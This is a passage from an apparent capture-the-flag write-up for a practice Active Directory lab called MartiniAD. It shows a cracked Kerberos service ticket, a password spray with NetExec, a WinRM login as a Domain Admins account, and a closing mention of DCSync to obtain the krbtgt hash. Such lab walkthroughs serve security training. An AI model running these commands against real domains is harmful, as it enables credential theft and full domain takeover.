36fed40f62b9838004386bb042fce8f74ef8b8227949069ceac375f70dfa19d41cca0191fa4a39d8d23530858ab401127e03d1d06620f3d6fbc11c43a081f0cf24256eb83b9b303c40e3004f076a76d4b7c5fb8e3721a9314a1543f5bcd3f95a99a82e2c4ef9e86209f7862c84a123d79a371a2107da0805309c264a7c42919875bdd000bdf81ec0fcc8f5a2a0c0ed794491e3be5c973132eb8839dfeb4558598701037b40d81e3804f4ae3d6dfe7618e8e363450635f453dc5e8a5326db7fe05e29a89c3de279d391b05eb68c0efeccdd4e42e3011c06ed18cd07001add80f345b334544f4f88a3c0763a906718a437bfce5239243731f2af48f89f5ca3f51f219bd7add40a4991d91a5fa41634a8053da47ae03e899167c7a9bef15e505baf6620f5aaa0a2741e5aad3d562fee9d3daed04c84cdd93ad06d20da5dacab6a166945feeaae1247751a208f3caba0ade8423375a2b87bb91b308427bbe2639d551f9fb1127e06969de1690268ae5e23251997826da77830646085939541e01816ea513f30195a5cd406343015961ced2c21deddff9fca1201b7d1eab026a7fb3815cd6913679da476ad8cf23ed47eeacf0c4879c8232784cbd304f9d778fcf82660929c63b2d497be2bb0103f717683a626dcf1efb76aa8a38466ef73b13:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Hash.Target......: $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTIN...f73b13
Time.Started.....: Fri Dec  4 19:56:07 2026 (1 sec)
Time.Estimated...: Fri Dec  4 19:56:08 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 19535.0 kH/s (7.82ms) @ Accel:1024 Loops:1 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 13762560/14344385 (95.94%)
Rejected.........: 0/13762560 (0.00%)
Restore.Point....: 12779520/14344385 (89.09%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 251599950 -> 0844133086
Hardware.Mon.#01.: Temp: 38c Util: 38% Core:1425MHz Mem:7001MHz Bus:8

Started: Fri Dec  4 19:56:06 2026
Stopped: Fri Dec  4 19:56:08 2026
```

The ticket was successfully cracked. I then tested the recovered password against the domain user list.

## Password Reuse

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ nxc ldap 10.0.24.40 -u users.txt -p '[REDACTED]' --continue-on-success
LDAP        10.0.24.40      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\Administrator:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\Guest:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\krbtgt:[REDACTED]
LDAP        10.0.24.40      389    DC01             [-] DRY.MARTINI.BARS\mprice:[REDACTED]
LDAP        10.0.24.40      389    DC01             [+] DRY.MARTINI.BARS\athena.t0:[REDACTED] (Pwn3d!)
LDAP        10.0.24.40      389    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:[REDACTED]
```

Bingo! The recovered password also worked for `athena.t0`. NetExec reported `(Pwn3d!)`, so I moved on to testing WinRM access.

## WinRM Access

The target exposes WinRM on port 5985. I used the `athena.t0` account to connect.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/MaritiniAD]
└─$ evil-winrm-py -i 10.0.24.40 -u athena.t0 -p '[REDACTED]'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.0.24.40:5985' as 'athena.t0'
evil-winrm-py PS C:\Users\athena.t0\Documents> whoami /all

USER INFORMATION
----------------

User Name     SID
============= ==============================================
dry\athena.t0 S-1-5-21-3716536509-2861296316-2740169710-1105


GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                           Attributes
========================================== ================ ============================================= ===============================================================
Everyone                                   Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users               Alias            S-1-5-32-555                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544                                  Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
DRY\Domain Admins                          Group            S-1-5-21-3716536509-2861296316-2740169710-512 Mandatory group, Enabled by default, Enabled group
DRY\Denied RODC Password Replication Group Alias            S-1-5-21-3716536509-2861296316-2740169710-572 Mandatory group, Enabled by default, Enabled group, Local Group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege            Increase base priority of a process                               Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                          Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

The output confirms that `athena.t0` belongs to `DRY\Domain Admins`.

## Final Objective: DCSync

To answer the final exercise question, the remaining step is to perform a DCSync attack against the domain and retrieve the `krbtgt` hash.

And that's it for MartiniAD!